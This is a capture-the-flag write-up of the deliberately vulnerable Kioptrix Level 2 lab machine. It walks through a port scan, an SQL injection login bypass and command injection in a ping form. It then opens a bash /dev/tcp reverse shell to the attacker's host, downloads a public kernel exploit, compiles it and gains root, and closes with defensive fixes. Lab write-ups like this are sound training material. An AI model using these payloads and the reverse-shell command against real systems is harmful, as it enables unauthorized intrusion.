# Kioptrix Level 2 — CTF Writeup

**Target:** 192.168.1.119

**Result:** Root access obtained.

> **AI disclosure:** AI was used to help explain the mechanics of the
> reverse shell command (how the TCP redirection works) and to help confirm
> system-info enumeration commands. All commands below were run and
> verified by me.

---

## Executive Summary

This engagement found a web login form vulnerable to SQL injection, which
bypassed authentication entirely. Behind that login was an admin console
that let authenticated users "ping" a machine on the network, a feature
that passed raw input straight to a shell command. That command injection
flaw was used to open a reverse shell back to the attacking machine, and a
known local kernel exploit was then compiled and run to escalate to root.

**Risk: High.** An unauthenticated SQL injection vulnerability led to
command injection and then full system compromise.

---

## Recon

**Step 1 — Host discovery and port scan**

```bash
sudo arp-scan 192.168.1.0-192.168.1.250
nmap -p- 192.168.1.119
```

![Nmap port scan](kioptrixlv2/ScreenShots/Nmapscan.png)

Identified the target at `192.168.1.119`, with several services open:

| Port | Service |
|------|---------|
| 22 | SSH |
| 80 | HTTP |
| 111 | RPCBIND |
| 443 | HTTPS |
| 631 | IPP (CUPS) |
| 840 | unknown |
| 3306 | MySQL |

Ports 80 and 443 pointed to a website worth checking first. MySQL on 3306
was also a strong signal that the site likely talks to a database, which
raised the odds of a SQL injection vulnerability before even loading the
page.

---

## Exploitation — Authentication Bypass

**Step 2 — SQL injection login bypass**

Browsing to `192.168.1.119` returned a "Remote System Administration
Login" page. Testing a classic SQLi bypass payload in the username field:

```
'or'1'='1'#
```

![Login bypass payload entered](kioptrixlv2/ScreenShots/ip-REmote-system-administration-login.png)

This bypassed the login entirely and landed on a "Basic Administrative Web
Console" with a feature to "Ping a Machine on the Network."

![Ping console after bypass](kioptrixlv2/ScreenShots/webpage%3A192-168-1-119-the-ping-machine.png)

**Why this worked:** the login query was almost certainly built by
concatenating the username directly into a SQL `WHERE` clause. The payload
turns the condition into something always true (`1=1`), and `#` comments
out whatever the original query expected after it, so the password check
never actually runs.

---

## Exploitation — Command Injection → Reverse Shell

**Step 3 — Testing the ping feature**

```
192.168.1.119; id
```

![Command injection confirmed via id](kioptrixlv2/ScreenShots/192-168-1-118-id.png)

Returned the output of `id` alongside the ping results, confirming the
input field passes straight to a shell command with no sanitization.
Chaining a second command with `;` is all it takes.

**Step 4 — Reverse shell**

Started a listener on the attacking machine:

```bash
nc -lvp 8080
```

Then submitted this as the "ping" input:

```
192.168.1.119; bash -i >& /dev/tcp/192.168.1.1/8080 0>&1
```

**What this command actually does:** `bash -i` starts an interactive shell.
`/dev/tcp/192.168.1.1/8080` isn't a real file. It's a Bash feature that
opens a TCP connection to that IP and port. `>&` redirects both stdout and
stderr into that connection, and `0>&1` redirects stdin to come from the
same place. The net effect: a live shell on the target, fully piped
through the network connection my `nc` listener was waiting on.

Result: an interactive shell on the target as the web server's user.

---

## Privilege Escalation — Local Kernel Exploit

**Step 5 — System enumeration**

```bash
lsb_release -a
```

![lsb_release output](kioptrixlv2/ScreenShots/lsb-release-a.png)

```bash
uname -a
```

![uname output](kioptrixlv2/ScreenShots/uname-a.png)

Identified the target as CentOS 4.5, running Linux kernel 2.6.9, an old
kernel with known public exploits.

**Step 6 — Finding an exploit**

```bash
searchsploit centos 2.6
```

![searchsploit results for CentOS 2.6](kioptrixlv2/ScreenShots/searchsploit-centos-2-6.png)

Returned a list of matching exploits for this kernel/OS combination. Given
the class walkthrough's direction, the exploit at `linux/local/9545.c` was
selected.

**Step 7 — Getting the exploit onto the target**

```bash
searchsploit -m 9545.c
python3 -m http.server 80
```

A simple Python HTTP server on the attacking machine made the exploit
source available to pull over.

On the target shell, the first download attempt failed:

```bash
wget http://192.168.1.1/<9545.c>
```

```
bash: syntax error near unexpected token `newline'
```

The angle brackets around the filename weren't part of the actual URL —
they got typed in by mistake and the shell choked on them. A `curl -O`
attempt with the same mistake failed the same way. Dropping the brackets
fixed it:

```bash
wget http://192.168.1.1/9545.c
```

![Successful wget of the exploit](kioptrixlv2/ScreenShots/wget-http%3A-192.168.1.1.9545.png)

This succeeded. Trying to run the file directly, before compiling it,
was the next mistake:

```bash
./9545.c
```

```
bash: ./9545.c: Permission denied
```

That error is really just "no execute bit set on this file yet" — it's C
*source code*, not a program. It needs to be compiled first, not chmod'd
and run as-is.

```bash
cd /tmp
chmod +x 9545.c
./9545.c
```

![chmod +x and failed direct execution attempt](kioptrixlv2/ScreenShots/chmod-+x.png)

```
./9545.c: line 1: /bin: is a directory
./9545.c: line 2: syntax error near unexpected token `('
```

Setting the execute bit didn't fix the underlying problem — the shell
was still trying to *run the C source as a shell script*, line by line,
which is why it chokes on the first line of actual C syntax. `/tmp` was
used because it's world-writable and didn't need elevated permissions to
drop a file there, but the file still needed to go through a compiler
before it could run.

**Step 8 — Compiling and running**

```bash
which gcc
```

![Confirming gcc is available](kioptrixlv2/ScreenShots/which-gcc.png)

```bash
gcc 9545.c -o notmalware
./notmalware
```

![Compiling and running, root shell obtained](kioptrixlv2/ScreenShots/gcc-9545.c-o-notmalware.png)

Checking `which gcc` first confirmed a compiler was actually available on
the target before trying to use one. Compiling against the target's own
kernel headers (since it's running on the target itself) produced a
working binary. Running it dropped straight into a root shell — confirmed
with `whoami` returning `root`.

---

## Key Lessons

| Mistake / gap | Correction |
|---|---|
| Didn't fully explain the TCP redirect mechanics on the first write of this step | Broke it down piece by piece (interactive shell, the `/dev/tcp` pseudo-file, stdout/stderr/stdin redirection) rather than just pasting the command |
| Tried to `chmod +x` and directly run a `.c` file before compiling it | A "permission denied" or shell syntax error on a source file is a sign it needs to go through `gcc` first, not that the execute bit is wrong |
| Jumped straight to compiling the exploit without confirming `gcc` existed | Checking `which gcc` first avoids wasting time if the compiler isn't present on the target |

## Fix / Defensive Recommendations

- **Input validation:** the login form needed parameterized queries, not
  string-concatenated SQL. This is the same root cause as the Mercury box.
- **Command injection:** the "ping" feature should never pass raw user
  input to a shell. If a ping feature is needed, validate the input is a
  well-formed IP/hostname and use a language-level networking call instead
  of shelling out.
- **Patch management:** a 2.6.9 kernel with a known, publicly available
  local privilege escalation exploit should have been patched or replaced
  long before this system was exposed to any network.

---
